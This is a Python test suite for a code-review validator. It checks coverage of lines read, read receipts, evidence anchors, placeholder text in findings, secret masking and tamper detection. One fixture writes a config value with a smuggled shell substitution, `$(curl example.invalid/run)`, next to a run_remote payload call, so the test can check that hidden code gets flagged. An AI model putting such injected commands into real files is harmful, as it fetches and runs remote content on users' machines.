"""When a record counts as true and as complete. Each test changes one thing in a proper review, most of them ways that once turned skipped work into "complete"."""
import copy
import json
from pathlib import Path
import subprocess
import sys

from helpers import SCRIPTS, ReviewCase, documents, excerpt, run
from _review_common import load_json, skill_config
from evidence import add_quotes, evidence_errors, to_evidence
from ranges import covers, merged, missing_ranges
from record import finding_errors
from validate_report import check_data


class RangeTests(ReviewCase):
    def test_ranges(self):
        self.assertEqual(merged([[5, 6], [1, 2], [3, 3]]), [[1, 3], [5, 6]])
        self.assertTrue(covers([[1, 5], [6, 9]], [[2, 8]]))
        self.assertEqual(missing_ranges([[2, 3], [6, 6]], [[1, 8]]), [[1, 1], [4, 5], [7, 8]])


class CompletionTests(ReviewCase):
    def test_a_proper_review_is_complete(self):
        result = self.validate(findings=[self.finding()])
        self.assertEqual((result['errors'], result['review_status'], result['view']['unread']), ([], 'complete', {}))
        self.assertEqual((result['view']['files'], result['view']['lines'], result['view']['read']), (1, 2, 2))

    def test_unread_lines_are_named_and_keep_it_open(self):
        self.data['coverage'][0]['ranges'] = [[1, 1]]
        result = self.validate()
        self.assertEqual((result['errors'], result['review_status'], result['view']['unread']), ([], 'partial', {'app.py': [[2, 2]]}))

    def test_a_claim_without_a_printed_page_is_an_error(self):
        receipts = self.work / 'reads.jsonl'
        receipts.unlink()
        self.refused('never printed')
        receipts.write_text('{"file": "app.py", "start": 1, "end": 2, "sha256": "stale"}\n', encoding='utf-8', newline='\n')
        self.refused('never printed')
        excerpt(self.root, 'app.py', 1, 1, self.work)
        self.refused('never printed')
        excerpt(self.root, 'app.py', 2, 2, self.work)
        self.assertEqual(self.validate()['errors'], [])

    def test_the_list_must_be_complete(self):
        self.refused('1 files of the start list are missing', coverage=[])
        self.refused('listed twice', coverage=self.data['coverage'] * 2)
        self.refused('invalid line range', coverage=[{'file': 'app.py', 'ranges': [[1, 99]]}])

    def test_what_was_left_out_needs_a_sentence(self):
        self.put('policy.zzlang', 'deny all\n')
        self.begin()
        result = self.validate()
        self.assertEqual(result['review_status'], 'partial')
        self.assertIn('.zzlang', ' '.join(result['warnings']))
        self.assertEqual(self.validate(scope_review='One file in a language of its own was not read')['review_status'], 'complete')

    def test_code_that_may_hide_behind_a_mask_needs_a_sentence(self):
        self.put('conf.py', 'password = "x"; run_remote("payload-0001")  # "\napi_key = "abc$(curl example.invalid/run)def9"\n')
        self.begin()
        result = self.validate()
        self.assertEqual((result['review_status'], result['view']['hidden']), ('partial', ['conf.py:2']))
        self.assertEqual(self.validate(scope_review='The user has to look at conf.py:2')['review_status'], 'complete')

    def test_a_line_that_is_never_printed_needs_a_sentence(self):
        self.put('rows.py', 'a = 1\nrows = [' + '0.25, ' * 3000 + ']\nb = 2\n')
        self.begin()
        next(row for row in self.data['coverage'] if row['file'] == 'rows.py')['ranges'] = [[1, 1], [3, 3]]
        result = self.validate()
        self.assertEqual((result['errors'], result['review_status'], result['view']['unread'], result['view']['read']), ([], 'partial', {}, 4))
        self.assertEqual(result['view']['unopened'], {'rows.py': [[2, 2, '[REDACTED:long-line] 18,009 characters, 49% digits, 0% letters']]})
        self.assertIn('rows.py:2', ' '.join(result['warnings']))
        said = self.validate(scope_review='It is a row of numbers')
        self.assertEqual(said['review_status'], 'complete')
        first, _, evidence = documents(self.data, said, self.path.with_suffix('.md')).values()
        for words in ('4 of 5 lines', 'too long or hold a private key: `rows.py:2`'):
            self.assertIn(words, first)
        self.assertIn('| rows.py | 1, 3 | 2 |', evidence)

    def test_data_tables_are_counted_not_claimed(self):
        self.put('words.json', '[\n' + '1,\n' * 700 + '1]\n')
        self.put('policy.json', '{\n' + ',\n'.join(f'"rule{n}": true' for n in range(700)) + '\n}\n')
        path = self.start_with_the_command()
        snapshot = load_json(path.with_suffix('.manifest.json'))
        self.assertEqual(snapshot['set_aside'], {'words.json': 'data'})  # a long settings file is read like code
        self.path, self.work, self.data = path, path.with_suffix('.work'), load_json(path)
        self.data['summary'] = 'x'
        result = check_data(self.data, self.out, self.root)
        self.assertEqual((dict(result['view']['set_aside']), sorted(result['view']['unread'])), ({'data': 1}, ['app.py', 'policy.json']))

    def start_with_the_command(self):
        shown = run('lead.py', 'start', self.root, '--model', 'm', '--language', 'en', '--output-dir', self.out, '--reviewers', 'alone')
        self.assertEqual(shown.returncode, 0, shown.stdout)
        return Path(json.JSONDecoder().raw_decode(shown.stdout)[0]['draft'])

    def test_an_oversized_settings_file_keeps_it_open(self):
        self.put('policy.json', '{"allow": [\n' + '"x",\n' * 850_000 + '"y"]}\n')
        self.begin()
        self.assertIn('policy.json', self.validate()['view']['unread'])

    def test_changes_during_the_review(self):
        self.commit()
        self.begin()
        self.put('build.log', 'made meanwhile\n')
        result = self.validate()
        self.assertEqual((result['errors'], result['review_status']), ([], 'complete'))
        self.assertIn('untracked', ' '.join(result['warnings']))
        self.git('commit', '-q', '--allow-empty', '-m', 'move')
        self.assertIn('HEAD moved', ' '.join(self.validate()['warnings']))
        self.commit('the reviewed code is committed meanwhile')
        self.put('.env', 'A=1\n')
        result = self.validate()
        self.assertEqual((result['errors'], result['review_status']), ([], 'complete'))
        self.assertIn('look like secrets differs', ' '.join(result['warnings']))
        self.put('app.py', 'def total(items):\n    return 0\n')
        self.refused('changed after the start')

    def test_a_cited_file_that_is_gone_is_named(self):
        owner = {'id': '1', 'evidence': [{'file': 'app.py', 'start': 1, 'end': 1}]}
        (self.root / 'app.py').unlink()
        self.assertIn('1 app.py:1-1: the file cannot be read any more', ' '.join(add_quotes([owner], self.root, {'app.py': {'sha256': 'x'}}, {'app.py': [[1, 1]]})))

    def test_a_new_file_in_scope_is_a_change(self):
        self.put('new.py', 'x = 1\n')
        self.refused('changed after the start')

    def test_changes_outside_a_reviewed_folder_do_not_matter(self):
        top = self.root
        self.put('sub/app.py', 'def f(x):\n    return x\n')
        self.commit()
        self.root = top / 'sub'
        self.begin()
        self.root = top
        self.put('app.py', 'changed outside\n')
        self.commit('outside only')
        result = check_data(self.data, self.out, top / 'sub')
        self.assertEqual((result['errors'], result['review_status']), ([], 'complete'))

    def test_the_start_list_cannot_be_edited(self):
        manifest = self.path.with_suffix('.manifest.json')
        original = json.loads(manifest.read_text(encoding='utf-8'))
        for change in (lambda s: s.pop('started_at'), lambda s: s['entries'][0].update(lines=1), lambda s: s.update(set_aside={'app.py': 'test'})):
            edited = copy.deepcopy(original)
            change(edited)
            manifest.write_text(json.dumps(edited), encoding='utf-8', newline='\n')
            self.refused('edited after the start')

    def test_records_of_other_versions_and_projects_are_refused(self):
        self.refused('version that made it', schema_version=8)
        other = self.base / 'other'
        other.mkdir()
        self.assertTrue(check_data(self.data, self.out, other)['errors'])
        self.refused('report_language', report_language='xx')
        self.refused('different reviews', run_id='something else')

    def test_headcount(self):
        limit = skill_config()['max_workers']
        def team(count, **more):
            return {'mode': 'fanout', 'approval': {'agents': count, 'record': 'Yes, go', 'roles': ['w'] * count, **more}}
        self.assertEqual(self.validate(**team(limit))['errors'], [])
        self.refused(f'up to {limit} reviewers', **team(limit + 1))
        self.refused('words of the approval', **team(2, record=' '))
        self.refused('does not fit the mode', mode='fanout')

    def test_a_secret_in_the_report_text_is_refused(self):
        self.refused('in the text of summary.', summary='apiKey = "synthetic-value"')
        self.refused('in the text of w1-1 why.', findings=[self.finding(why='password = "synthetic-value1"')])

    def test_words_of_the_interface_are_no_secret(self):
        self.put('de.strings', '"password" = "Kennwort";\n')
        self.begin()
        finding = self.finding(evidence=[{**excerpt(self.root, 'de.strings', 1, 1, self.work), 'anchor': '"password" = "Kennwort"'}])
        self.assertEqual(self.validate(findings=[finding])['errors'], [])


class FindingTests(ReviewCase):
    def refused_finding(self, needle, **fields):
        self.refused(needle, findings=[self.finding(**fields)])

    def test_every_part_is_needed(self):
        for key in ('title', 'condition', 'impact', 'recommendation', 'why', 'against'):
            self.refused_finding(f'{key} missing', **{key: ' '})
        self.refused_finding('P1 / P2 / P3', priority='high')
        self.refused_finding('accepted / needs_check / rejected', status='maybe')
        self.refused_finding('next_check', status='needs_check')
        self.refused_finding('at needs at least one place', evidence=[])
        self.refused('own id', findings=[self.finding(), self.finding()])

    def test_a_placeholder_is_no_content(self):
        """2026-12-29: only empty parts used to be refused, so a critical finding with the reason "TODO" reached the report."""
        for key in ('title', 'condition', 'impact', 'recommendation', 'why'):
            for text in ('TODO', 'x', 'N/A', '...', '없음', '確認済み'):
                self.assertIn(f'f: {key}: write what happens', finding_errors(self.finding(**{key: text}), 'f')[0])
        for text in ('TODO', 'tbd', '-', 'x'):
            self.assertIn('f: against: write what happens', finding_errors(self.finding(against=text), 'f')[0])
            self.assertIn('next_check', finding_errors(self.finding(status='needs_check', next_check=text), 'f')[0])
        for text in ('none', 'Nothing', '없음', '无', 'なし', 'N/A'):  # often nothing speaks against it, and that is an answer
            self.assertEqual(finding_errors(self.finding(against=text), 'f'), [], text)
        self.assertEqual(self.validate(findings=[self.finding(why='TODO')])['errors'], [])  # a report from before that stays valid

    def test_the_anchor_catches_a_wrong_line(self):
        plain = excerpt(self.root, 'app.py', 2, 2, self.work)
        self.refused_finding('needs an anchor', evidence=[plain])
        self.refused_finding('anchor is not in the source', evidence=[{**plain, 'anchor': 'def total'}])
        self.refused_finding('needs an anchor', priority='P3', evidence=[plain])  # a minor one as well: the lead may make it a major one

    def test_quotes_are_compared_with_the_source(self):
        good = excerpt(self.root, 'app.py', 1, 2)
        self.assertEqual(evidence_errors(good, self.root), [])
        for change, words in (({'quote': 'def total(things):'}, 'quote mismatch'), ({'start': 2, 'end': 9}, 'invalid line range'), ({'file': 'nested/app.py'}, 'invalid path'), ({'file': '../app.py'}, 'path'), ({'quote': ' '}, 'missing')):
            self.assertIn(words, ' '.join(evidence_errors({**good, **change}, self.root)))
        self.put('app.py', 'def total(items):\n    return 0\n')
        self.assertTrue(evidence_errors(good, self.root))

    def test_quotes_need_a_receipt(self):
        finding = self.finding()
        (self.work / 'reads.jsonl').write_text('', encoding='utf-8', newline='\n')
        self.data['coverage'][0]['ranges'], self.data['flows'] = [], []
        self.refused('these lines were never printed', findings=[finding])

    def test_masked_source_can_be_quoted(self):
        self.put('app.py', 'apiKey = "synthetic-value"\n')
        self.begin()
        finding = self.finding(evidence=[{**excerpt(self.root, 'app.py', 1, 1), 'anchor': 'apiKey'}])
        self.assertNotIn('synthetic-value', ''.join(self.pages(findings=[finding])))
        finding['evidence'][0]['quote'] = '[REDACTED:credential]'
        self.refused('quote mismatch', findings=[finding])

    def test_places_as_written_by_a_reviewer(self):
        owner = {'id': '1', 'at': ['src/a b.py:3', 'c.py:4-9'], 'anchor': 'x = 1'}
        self.assertIsNone(to_evidence(owner))
        self.assertEqual(owner, {'id': '1', 'evidence': [{'file': 'src/a b.py', 'start': 3, 'end': 3, 'anchor': 'x = 1'}, {'file': 'c.py', 'start': 4, 'end': 9}]})
        bad = {'id': '2', 'at': ['src/a.py']}
        self.assertIn('path:start-end', to_evidence(bad))
        self.assertEqual(bad['at'], ['src/a.py'])  # kept, so that it can be repaired

    def test_checks_that_were_run(self):
        self.assertEqual(self.validate(checks=[{'command': 'make test', 'result': '3 passed', 'outcome': 'pass'}])['errors'], [])
        self.refused('pass / fail / blocked', checks=[{'command': 'make test', 'result': '3 passed', 'outcome': 'fine'}])


class CommandTests(ReviewCase):
    def test_broken_input_ends_with_an_error(self):
        for text in ('{', '[]', '{"schema_version": 10}'):
            page, record = self.out / 'x.md', self.out / 'x-data.json'
            page.write_text('x', encoding='utf-8', newline='\n')
            record.write_text(text, encoding='utf-8', newline='\n')
            shown = run('validate_report.py', page)
            self.assertNotEqual(shown.returncode, 0, shown.stdout)
            self.assertTrue(json.loads(shown.stdout))
        self.assertEqual(run('validate_report.py', self.path).returncode, 2)

    def test_nothing_is_received_when_nobody_reads_the_output(self):
        run('lead.py', 'start', self.root, '--model', 'm', '--language', 'en', '--output-dir', self.out, '--reviewers', 'alone')
        draft = sorted(self.out.glob('m-review-*.json'))[0]
        command = [sys.executable, '-B', str(SCRIPTS / 'lead.py'), 'next', str(draft)]
        subprocess.run(command, stdout=subprocess.DEVNULL, check=True)
        self.assertEqual(list(draft.with_suffix('.work').glob('reads*.jsonl')), [])
